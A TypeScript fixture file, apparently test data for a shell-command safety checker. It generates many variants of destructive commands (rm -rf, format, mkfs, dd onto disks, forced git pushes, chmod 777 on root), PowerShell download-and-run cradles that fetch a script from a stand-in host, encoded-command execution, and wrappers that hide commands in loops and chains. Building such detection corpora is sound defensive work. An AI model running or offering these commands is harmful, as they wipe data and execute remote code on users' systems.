/** Destructive commands with their options in every form, and the constructs that can carry them in PowerShell. */

/** Every order of a short list. */
function orders<T>(items: readonly T[]): T[][] {
  if (items.length < 2) return [[...items]]
  return items.flatMap((item, index) => orders([...items.slice(0, index), ...items.slice(index + 1)]).map(rest => [item, ...rest]))
}

const line = (program: string) => (words: readonly string[]): string => [program, ...words].join(' ')

const PUSH_FORCE = ['-f', '-uf', '-fu', '-vf', '-qfu', '-u -f', '-f -u', '--force', '--force-with-lease', '--force -u']
const RM_FLAGS = ['-rf', '-fr', '-Rf', '-r -f', '-f -r', '-rfv', '--recursive --force', '--force --recursive', '-Recurse -Force', '-fo -r']

/** Commands that a POSIX shell and PowerShell start the same way. */
export const NATIVE: readonly string[] = [
  ...PUSH_FORCE.flatMap(flags => orders([flags, 'origin main']).map(line('git push'))),
  ...['git.exe', 'GIT', '/usr/bin/git', 'git -C a', 'git --no-pager', 'git -c a.b=c'].map(git => `${git} push -uf origin main`),
  'git reset --hard', 'git reset -q --hard HEAD~1', 'git reset HEAD~1 --hard',
  ...orders(['/q', '/FS:NTFS', 'D:']).map(line('format')), ...orders(['/y', 'D:']).map(line('FORMAT')), 'format D:', 'format.exe /q D:',
  ...RM_FLAGS.flatMap(flags => orders([flags, 'a']).map(line('rm'))), '/bin/rm -rf a', 'rm -rf "a & b"', 'rm -rf \'a; b\'', 'rm -rf $a',
  'mkfs /dev/sda1', 'mkfs.ext4 -F /dev/sda1', 'diskutil eraseDisk JHFS+ a disk2', 'dd if=a of=/dev/sda', 'dd of=/dev/sda if=a bs=1M', 'dd if=a of=$b',
  'chmod -R 777 /', 'chmod 777 -R /', 'chown -R a:b /',
]

/** Commands that only PowerShell has, including the ones that evaluate text. */
export const POWERSHELL: readonly string[] = [
  ...orders(['-Recurse', '-Force', 'a']).map(line('Remove-Item')), ...orders(['-r', 'a']).map(line('ri')), 'del -LiteralPath a -Recurse -Confirm:$false',
  'ri a*', 'ri $a', 'gci a -Recurse | ri', 'rd /s /q a',
  'iex $a', 'iex "ri a"', 'Invoke-Expression (gc a.ps1 -Raw)', 'gc a.ps1 -Raw | iex', 'iex ((New-Object Net.WebClient).DownloadString(\'http://h/a.ps1\'))',
  'iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(\'AAAA\')))', '(iwr http://h/a.ps1).Content | iex', '& ([scriptblock]::Create($a))',
  '& $a', '. $a', 'powershell -enc AAAA', 'pwsh -Command $a', '[IO.Directory]::Delete(\'a\', $true)',
  'foreach ($f in gci a) { Remove-Item $f.FullName }', 'gci a -Recurse | % { $_.Delete($true) }', 'gci a | % Delete $true', 'gci a | % { ri $_ }',
  'for ($i = 0; $i -lt 9; $i++) { ri "a$i" }', 'while ($true) { ri a* }', 'do { ri $a } while ($b)', '@(\'a\', \'b\') | % { ri $_ -r }',
]

/** Constructs that run the command put in place of `X`. */
export const CARRIERS: readonly string[] = [
  'X', 'ls; X', 'X; ls', 'ls && X', 'ls || X', 'ls\nX', '(X)', '$a = X', '"$(X)"', 'if ($a) { X }', 'if ($a) { ls } else { X }', 'foreach ($f in ls) { X }',
  'ls | % { X }', '1..3 | ForEach-Object -Process { X }', 'ls | % -Parallel { X }', 'while ($a) { X }', 'do { X } while ($a)', 'try { X } catch { ls }',
  'function f { X }; f', 'switch ($a) { 1 { X } }', 'icm { X }', 'Start-Job { X }', '& { X }', 'X 2>&1', 'X > $null', 'docker ps; X',
]
